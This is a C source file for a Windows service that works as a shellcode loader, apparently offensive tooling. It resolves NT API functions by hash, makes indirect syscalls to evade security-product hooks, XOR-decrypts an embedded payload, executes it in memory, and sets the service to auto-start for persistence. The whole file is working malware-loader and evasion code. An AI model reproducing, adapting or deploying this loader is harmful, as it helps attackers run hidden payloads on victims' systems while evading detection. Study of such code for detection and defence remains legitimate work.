#include <windows.h>
#include <stdio.h>

extern int SHELLCODE_SIZE;
extern unsigned char SHELLCODE_BUFFER[];
extern unsigned char KEY_BUFFER[];
extern char SERVICE_NAME[];
extern char SERVICE_DESCR[];

SERVICE_STATUS serviceStatus;
SERVICE_STATUS_HANDLE statusHandle;
HANDLE css_ServiceStopEvent = NULL;

void WINAPI ServiceCtrlHandler(DWORD dwControl) {
    if (dwControl == SERVICE_CONTROL_STOP) {
        ExitProcess(0);
    }
}

#ifdef _WIN64
char* task_memcpy(char* dst, char* src, size_t size) {
    if (!dst || !src) return 0;
    char* d = dst;
    char* s = src;
    for (size_t i = 0; i < size; i++) *d++ = *s++;
    return dst;
}
#else
char* task_memcpy(char* dst, char* src, size_t size) {
    if (!dst || !src) return 0;
    char* d = dst;
    char* end = dst + size;
    while (d != end) *d++ = *src++;
    return dst;
}
#endif

void* task_memset(void* ptr, int value, size_t size) {
    if (!ptr) return 0;
    char* d = ptr;
    while (size--) *d++ = (char)value;
    return ptr;
}

unsigned char* findNtdllViaLdr() {
    unsigned char* p;
#ifdef _WIN64
    __asm__ volatile("movq %%gs:0x60, %0" : "=r"(p));
    p = *(unsigned char**)(p + 0x18);
#else
    __asm__ volatile("movl %%fs:0x30, %0" : "=r"(p));
    p = *(unsigned char**)(p + 0xc);
#endif
    while (1) {
        if (*(unsigned short*)p == 0x5A4D) {
            ptrdiff_t e_lfanew = *(int*)(p + 0x3c);
            if ((size_t)(e_lfanew - 0x40) <= 0x3BF &&
                *(unsigned int*)(p + e_lfanew) == 0x4550)
                return p;
        }
        p--;
    }
}

unsigned int updateHash(unsigned int hash, char c) {
    unsigned int v = hash + (signed char)c;
    unsigned int r = v + (v >> 8);
    return r ^ (r << 7);
}

unsigned int finalizeHash(unsigned int hash) {
    hash = hash + (hash ^ 9);
    hash = hash ^ (hash << 13);
    hash = hash + (hash >> 19);
    return hash;
}

unsigned int returnCharHash(char* str) {
    unsigned int hash = 16;
    while (*str) {
        hash = updateHash(hash, *str++);
    }
    return finalizeHash(hash);
}

void* findFunctionPtr_basic(unsigned int hash, unsigned char* base) {
    int e_lfanew = *(int*)(base + 0x3c);
#ifdef _WIN64
    unsigned char* exp = base + *(unsigned int*)(base + e_lfanew + 0x88);
#else
    unsigned char* exp = base + *(unsigned int*)(base + e_lfanew + 0x78);
#endif
    unsigned int* names = (unsigned int*)(base + *(unsigned int*)(exp + 0x20));
    unsigned int numNames = *(unsigned int*)(exp + 0x18);
    for (unsigned int i = 0; i < numNames; i++) {
        if (returnCharHash((char*)(base + names[i])) == hash) {
            return (void*)(base + *(unsigned int*)(base + *(unsigned int*)(exp + 0x1c) +
                *(unsigned short*)(base + *(unsigned int*)(exp + 0x24) + i * 2) * 4));
        }
    }
    return 0;
}

unsigned short pivotSyscallJumps(unsigned char* func, int count, int flag) {
    while (1) {
        if (func[-1] == 0xCC) return 0;
        if (flag == 0) func -= 0x20;
        unsigned char b0 = func[0];
        unsigned char b3 = func[3];
        if (b3 == 0xE9 || b0 == 0xE9) {
            count++;
            flag = 0;
            continue;
        }
#ifdef _WIN64
        if (b0 == 0x4C && func[1] == 0x8B && func[2] == 0xD1 &&
            b3 == 0xB8 && func[6] == 0)
            return ((func[5] << 8) | func[4]) + count;
#else
        if (b0 == 0xB8 && func[5] == 0xE8 && func[6] == 0x03 &&
            func[0xd] == 0x8B && func[0xe] == 0xD4)
            return ((func[2] << 8) | func[1]) + count;
#endif
        return 0;
    }
}

unsigned char* getSyscallAddr(unsigned char* addr) {
    unsigned char* p = addr;
    unsigned char* end = addr + 0x14;
#ifdef _WIN64
    do {
        if (p[0] == 0x0F && p[1] == 0x05 && p[2] == 0xC3) return p;
        p++;
    } while (end != p);
#else
    do {
        if (p[0] == 0x0F && p[1] == 0x34 && p[2] == 0xC3) return p;
        p++;
    } while (end != p);
#endif
    return 0;
}

#ifdef _WIN64
__asm__(
".text\n"
".globl WarCallNtAllocateVirtualMemory\n"
".def WarCallNtAllocateVirtualMemory; .scl 2; .type 32; .endef\n"
"WarCallNtAllocateVirtualMemory:\n"
"jmp syscallArg7\n"
".globl WarCallNtProtectVirtualMemory\n"
".def WarCallNtProtectVirtualMemory; .scl 2; .type 32; .endef\n"
"WarCallNtProtectVirtualMemory:\n"
"jmp syscallArg6\n"
".globl WarCallNtWaitForSingleObject\n"
".def WarCallNtWaitForSingleObject; .scl 2; .type 32; .endef\n"
"WarCallNtWaitForSingleObject:\n"
"jmp syscallArg4\n"
".globl WarCallNtCreateThreadEx\n"
".def WarCallNtCreateThreadEx; .scl 2; .type 32; .endef\n"
"WarCallNtCreateThreadEx:\n"
"jmp syscallArg12\n"
"syscallArg4:\n"
"mov %rcx, %r10\n"
"mov %r9, %rax\n"
"jmp *0x28(%rsp)\n"
"syscallArg6:\n"
"mov %rcx, %r10\n"
"mov 0x30(%rsp), %rax\n"
"jmp *0x38(%rsp)\n"
"syscallArg7:\n"
"mov %rcx, %r10\n"
"mov 0x38(%rsp), %rax\n"
"jmp *0x40(%rsp)\n"
"syscallArg12:\n"
"mov %rcx, %r10\n"
"mov 0x60(%rsp), %rax\n"
"jmp *0x68(%rsp)\n"
);
#endif

typedef NTSTATUS (NTAPI *NtAllocateVirtualMemory_t)(HANDLE, PVOID*, ULONG_PTR, PSIZE_T, ULONG, ULONG);
typedef NTSTATUS (NTAPI *NtProtectVirtualMemory_t)(HANDLE, PVOID*, PSIZE_T, ULONG, PULONG);
typedef NTSTATUS (NTAPI *NtCreateThreadEx_t)(PHANDLE, ACCESS_MASK, PVOID, HANDLE, PVOID, PVOID, ULONG, SIZE_T, SIZE_T, SIZE_T, PVOID);
typedef NTSTATUS (NTAPI *NtWaitForSingleObject_t)(HANDLE, BOOLEAN, PLARGE_INTEGER);

#ifdef _WIN64
extern NTSTATUS WarCallNtAllocateVirtualMemory(HANDLE, PVOID*, ULONG_PTR, PSIZE_T, ULONG, ULONG, unsigned short, void*);
extern NTSTATUS WarCallNtProtectVirtualMemory(HANDLE, PVOID*, PSIZE_T, ULONG, PULONG, unsigned short, void*);
extern NTSTATUS WarCallNtCreateThreadEx(PHANDLE, ACCESS_MASK, PVOID, HANDLE, PVOID, PVOID, ULONG, SIZE_T, SIZE_T, SIZE_T, PVOID, unsigned short, void*);
extern NTSTATUS WarCallNtWaitForSingleObject(HANDLE, BOOLEAN, PLARGE_INTEGER, unsigned short, void*);
#else
extern NTSTATUS WarCallNtAllocateVirtualMemory(HANDLE, PVOID*, ULONG_PTR, PSIZE_T, ULONG, ULONG, unsigned short, void*);
extern NTSTATUS WarCallNtProtectVirtualMemory(HANDLE, PVOID*, PSIZE_T, ULONG, PULONG, unsigned short, void*);
extern NTSTATUS WarCallNtCreateThreadEx(PHANDLE, ACCESS_MASK, PVOID, HANDLE, PVOID, PVOID, ULONG, SIZE_T, SIZE_T, SIZE_T, PVOID, unsigned short, void*);
extern NTSTATUS WarCallNtWaitForSingleObject(HANDLE, BOOLEAN, PLARGE_INTEGER, unsigned short, void*);
#endif

int SvcMain() {
    unsigned char* ntdll = findNtdllViaLdr();
    if (!ntdll) return 0;
#ifdef _WIN64
    PVOID base = 0;
    SIZE_T size = SHELLCODE_SIZE;
    ULONG oldProtect;
    HANDLE hThread = 0;
    void* pProtect = findFunctionPtr_basic(0xce1f3910, ntdll);
    void* pAllocate = findFunctionPtr_basic(0xdf411511, ntdll);
    void* pWait = findFunctionPtr_basic(0x6a470315, ntdll);
    void* pCreateThread = findFunctionPtr_basic(0xd91c3f58, ntdll);
    unsigned short ssnProtect = pivotSyscallJumps((unsigned char*)pProtect, 0, 1);
    unsigned short ssnAllocate = pivotSyscallJumps((unsigned char*)pAllocate, 0, 1);
    unsigned short ssnWait = pivotSyscallJumps((unsigned char*)pWait, 0, 1);
    unsigned short ssnCreate = pivotSyscallJumps((unsigned char*)pCreateThread, 0, 1);
    unsigned char* scProtect = getSyscallAddr((unsigned char*)pProtect);
    unsigned char* scAllocate = getSyscallAddr((unsigned char*)pAllocate);
    unsigned char* scWait = getSyscallAddr((unsigned char*)pWait);
    unsigned char* scCreate = getSyscallAddr((unsigned char*)pCreateThread);
    WarCallNtAllocateVirtualMemory((HANDLE)-1, &base, 0, &size, MEM_COMMIT|MEM_RESERVE, PAGE_READWRITE, ssnAllocate, scAllocate);
    if (!base) return 0;
    task_memcpy((char*)base, (char*)SHELLCODE_BUFFER, SHELLCODE_SIZE);
    task_memset(SHELLCODE_BUFFER, 0, SHELLCODE_SIZE);
    int i, keyIndex;
    for (i = 0, keyIndex = 0; i < SHELLCODE_SIZE; i++) {
        ((unsigned char*)base)[i] ^= KEY_BUFFER[keyIndex];
        if (keyIndex == 7) keyIndex = 0;
        else keyIndex++;
    }
    WarCallNtProtectVirtualMemory((HANDLE)-1, &base, &size, PAGE_EXECUTE_READ, &oldProtect, ssnProtect, scProtect);
    WarCallNtCreateThreadEx(&hThread, 0x1F03FF, NULL, (HANDLE)-1, base, NULL, 0, 0, 0x20000, 0x20000, NULL, ssnCreate, scCreate);
    WarCallNtWaitForSingleObject((HANDLE)-1, FALSE, NULL, ssnWait, scWait);
#else
    ULONG oldProtect;
    PVOID base = 0;
    SIZE_T size = SHELLCODE_SIZE;
    HANDLE hThread = 0;
    void* pProtect = findFunctionPtr_basic(0xce1f3910, ntdll);
    void* pAllocate = findFunctionPtr_basic(0xdf411511, ntdll);
    void* pWait = findFunctionPtr_basic(0x6a470315, ntdll);
    void* pCreateThread = findFunctionPtr_basic(0xd91c3f58, ntdll);
    unsigned short ssnProtect = pivotSyscallJumps((unsigned char*)pProtect, 0, 1);
    unsigned short ssnAllocate = pivotSyscallJumps((unsigned char*)pAllocate, 0, 1);
    unsigned short ssnWait = pivotSyscallJumps((unsigned char*)pWait, 0, 1);
    unsigned short ssnCreate = pivotSyscallJumps((unsigned char*)pCreateThread, 0, 1);
    unsigned char* scProtect = getSyscallAddr((unsigned char*)pProtect);
    unsigned char* scAllocate = getSyscallAddr((unsigned char*)pAllocate);
    unsigned char* scWait = getSyscallAddr((unsigned char*)pWait);
    unsigned char* scCreate = getSyscallAddr((unsigned char*)pCreateThread);
    SYSTEM_INFO si = {0};
    GetNativeSystemInfo(&si);
    if (si.wProcessorArchitecture == PROCESSOR_ARCHITECTURE_AMD64) {
        ((NtAllocateVirtualMemory_t)pAllocate)((HANDLE)-1, &base, 0, &size, MEM_COMMIT|MEM_RESERVE, PAGE_READWRITE);
        if (!base) return 0;
        task_memcpy((char*)base, (char*)SHELLCODE_BUFFER, SHELLCODE_SIZE);
        task_memset(SHELLCODE_BUFFER, 0, SHELLCODE_SIZE);
        int i, keyIndex;
        for (i = 0, keyIndex = 0; i < SHELLCODE_SIZE; i++) {
            ((unsigned char*)base)[i] ^= KEY_BUFFER[keyIndex];
            if (keyIndex == 7) keyIndex = 0;
            else keyIndex++;
        }
        ((NtProtectVirtualMemory_t)pProtect)((HANDLE)-1, &base, &size, PAGE_EXECUTE_READ, &oldProtect);
        ((NtCreateThreadEx_t)pCreateThread)(&hThread, 0x1F03FF, NULL, (HANDLE)-1, base, NULL, 0, 0, 0x20000, 0x20000, NULL);
        ((NtWaitForSingleObject_t)pWait)((HANDLE)-1, FALSE, NULL);
    } else {
        WarCallNtAllocateVirtualMemory((HANDLE)-1, &base, 0, &size, MEM_COMMIT|MEM_RESERVE, PAGE_READWRITE, ssnAllocate, scAllocate);
        if (!base) return 0;
        task_memcpy((char*)base, (char*)SHELLCODE_BUFFER, SHELLCODE_SIZE);
        task_memset(SHELLCODE_BUFFER, 0, SHELLCODE_SIZE);
        int i, keyIndex;
        for (i = 0, keyIndex = 0; i < SHELLCODE_SIZE; i++) {
            ((unsigned char*)base)[i] ^= KEY_BUFFER[keyIndex];
            if (keyIndex == 7) keyIndex = 0;
            else keyIndex++;
        }
        WarCallNtProtectVirtualMemory((HANDLE)-1, &base, &size, PAGE_EXECUTE_READ, &oldProtect, ssnProtect, scProtect);
        WarCallNtCreateThreadEx(&hThread, 0x1F03FF, NULL, (HANDLE)-1, base, NULL, 0, 0, 0x20000, 0x20000, NULL, ssnCreate, scCreate);
        WarCallNtWaitForSingleObject((HANDLE)-1, FALSE, NULL, ssnWait, scWait);
    }
#endif
    return 0;
}

void SetPersistence() {
    SERVICE_DESCRIPTIONA descr;
    descr.lpDescription = SERVICE_DESCR;
    SC_HANDLE scm = OpenSCManagerA(NULL, NULL, SC_MANAGER_ALL_ACCESS);
    if (!scm) return;
    SC_HANDLE svc = OpenServiceA(scm, SERVICE_NAME, SERVICE_CHANGE_CONFIG);
    if (!svc) {
        CloseServiceHandle(scm);
        return;
    }
    ChangeServiceConfigA(svc, SERVICE_NO_CHANGE, SERVICE_AUTO_START, SERVICE_NO_CHANGE,
        NULL, NULL, NULL, NULL, NULL, NULL, NULL);
    ChangeServiceConfig2A(svc, SERVICE_CONFIG_DESCRIPTION, &descr);
}

void WINAPI ServiceMain(DWORD argc, LPTSTR* argv) {
    statusHandle = RegisterServiceCtrlHandlerA(SERVICE_NAME, ServiceCtrlHandler);
    if (!statusHandle) return;
    serviceStatus.dwWaitHint = 0;
    serviceStatus.dwServiceType = SERVICE_WIN32_OWN_PROCESS;
    serviceStatus.dwCurrentState = SERVICE_START_PENDING;
    serviceStatus.dwCheckPoint = 0;
    serviceStatus.dwServiceSpecificExitCode = 0;
    serviceStatus.dwWin32ExitCode = 0;
    serviceStatus.dwControlsAccepted = 0;
    if (!SetServiceStatus(statusHandle, &serviceStatus)) return;
    css_ServiceStopEvent = CreateEventA(NULL, TRUE, FALSE, NULL);
    if (!css_ServiceStopEvent) {
        serviceStatus.dwControlsAccepted = 0;
        serviceStatus.dwCurrentState = SERVICE_STOPPED;
        serviceStatus.dwWin32ExitCode = GetLastError();
        serviceStatus.dwCheckPoint = 1;
    } else {
        serviceStatus.dwControlsAccepted = SERVICE_ACCEPT_STOP;
        serviceStatus.dwCurrentState = SERVICE_RUNNING;
        serviceStatus.dwCheckPoint = 0;
        serviceStatus.dwWin32ExitCode = 0;
        if (!SetServiceStatus(statusHandle, &serviceStatus)) return;
        SetPersistence();
        SvcMain();
        serviceStatus.dwWin32ExitCode = 0;
        serviceStatus.dwControlsAccepted = 0;
        serviceStatus.dwCurrentState = SERVICE_STOPPED;
        serviceStatus.dwCheckPoint = 3;
    }
    SetServiceStatus(statusHandle, &serviceStatus);
}

int main() {
    SERVICE_TABLE_ENTRYA table[2] = {
        { SERVICE_NAME, ServiceMain },
        { NULL, NULL }
    };
    return StartServiceCtrlDispatcherA(table) != 0;
}
